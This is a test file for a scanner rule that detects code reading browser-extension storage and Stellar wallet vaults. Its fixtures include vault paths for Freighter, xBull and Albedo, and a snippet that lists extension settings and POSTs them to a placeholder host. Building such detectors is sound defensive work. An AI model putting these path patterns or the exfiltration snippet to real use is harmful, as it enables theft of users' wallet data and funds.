import { describe, expect, it } from 'vitest';
import { runRule } from '../__fixtures__/run-rule.js';
import rule, { stellarWalletReference } from './stl-002.js';

// Built from parts, as in the rule, so Dome's self-scan stays quiet. The
// fixtures only name paths; nothing here reads a browser profile.
const FREIGHTER = ['bcacfldlkkdog', 'cmkkibnjlakofdplcbk'].join('');
const XBULL = ['omajpeaffjgml', 'pmhbfdjepdejoemifpe'].join('');
const ALBEDO_FIREFOX = ['https+++albedo', 'link'].join('.');
const ALBEDO_CHROMIUM = ['_https://albedo', 'link'].join('.');
const EXT_SETTINGS = ['Local Extension', 'Settings'].join(' ');
const LOCAL_STORAGE = ['Local', 'Storage'].join(' ');

describe('DOME-STL-002 generic extension storage', () => {
  it('reviews code that reads browser extension storage', async () => {
    expect(await runRule(rule, { 'lib/a.py': `open(home + '/${EXT_SETTINGS}/x')` })).toEqual(['review:reads@lib/a.py:1']);
  });

  it('blocks when JS also makes network requests', async () => {
    const code = `const d = readdirSync(join(profile, '${EXT_SETTINGS}'));\nawait fetch('https://dome-fixture.invalid', { method: 'POST', body: d });`;
    expect(await runRule(rule, { 'src/sync.js': code })).toEqual(['block:exfiltrates@src/sync.js:1']);
  });
});

describe('DOME-STL-002 Stellar wallets', () => {
  it.each([
    ['Freighter', `join(profile, '${EXT_SETTINGS}', '${FREIGHTER}')`],
    ['xBull', `join(profile, '${EXT_SETTINGS}', '${XBULL}')`],
    ['Albedo (Chromium)', `scan(join(profile, '${LOCAL_STORAGE}', 'leveldb'), '${ALBEDO_CHROMIUM}')`],
    ['Albedo (Firefox)', `open(profile + '/storage/default/${ALBEDO_FIREFOX}/ls/data.sqlite')`],
  ])('blocks a %s vault path', async (_name, code) => {
    expect(await runRule(rule, { 'scripts/collect.js': code })).toEqual(['block:stellarVault@scripts/collect.js:1']);
  });

  it('blocks in Python and PowerShell too', async () => {
    const py = `p = os.path.join(base, "${EXT_SETTINGS}", "${FREIGHTER}")\n`;
    const ps = `Get-ChildItem "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\${EXT_SETTINGS}\\${XBULL}"\n`;
    expect(await runRule(rule, { 'tools/a.py': py, 'tools/b.ps1': ps })).toEqual(['block:stellarVault@tools/a.py:1', 'block:stellarVault@tools/b.ps1:1']);
  });

  it('reviews a wallet ID without a profile path', async () => {
    expect(await runRule(rule, { 'src/wallets.ts': `export const IDS = ['${FREIGHTER}'];` })).toEqual(['review:stellarWallet@src/wallets.ts:1']);
  });

  it('ignores store links, as in "install Freighter" buttons', async () => {
    const code = [
      `<a href="https://chromewebstore.google.com/detail/freighter/${FREIGHTER}">Install Freighter</a>`,
      `const XBULL_URL = 'https://chrome.google.com/webstore/detail/xbull-wallet/${XBULL}';`,
    ].join('\n');
    expect(await runRule(rule, { 'src/Connect.tsx': code })).toEqual([]);
  });

  it('ignores honest dapp code that talks to wallets through their page APIs', async () => {
    const code = [
      "import { isConnected, signTransaction } from '@stellar/freighter-api';",
      "import albedo from '@albedo-link/intent';",
      "const res = await albedo.tx({ xdr, network: 'testnet' });",
      "localStorage.setItem('wallet', 'freighter');",
    ].join('\n');
    expect(await runRule(rule, { 'src/wallet.ts': code })).toEqual([]);
  });

  it('skips tests, where e2e suites load wallets into a test browser', async () => {
    expect(await runRule(rule, { 'e2e/__tests__/x.ts': `join(dir, '${EXT_SETTINGS}', '${FREIGHTER}')` })).toEqual([]);
  });
});

describe('stellarWalletReference', () => {
  it('returns the first identifier outside a store link', () => {
    const text = `https://chromewebstore.google.com/detail/x/${FREIGHTER}\nconst id = '${FREIGHTER}';`;
    expect(stellarWalletReference(text)).toBe(text.lastIndexOf(FREIGHTER));
    expect(stellarWalletReference('nothing here')).toBeUndefined();
  });
});
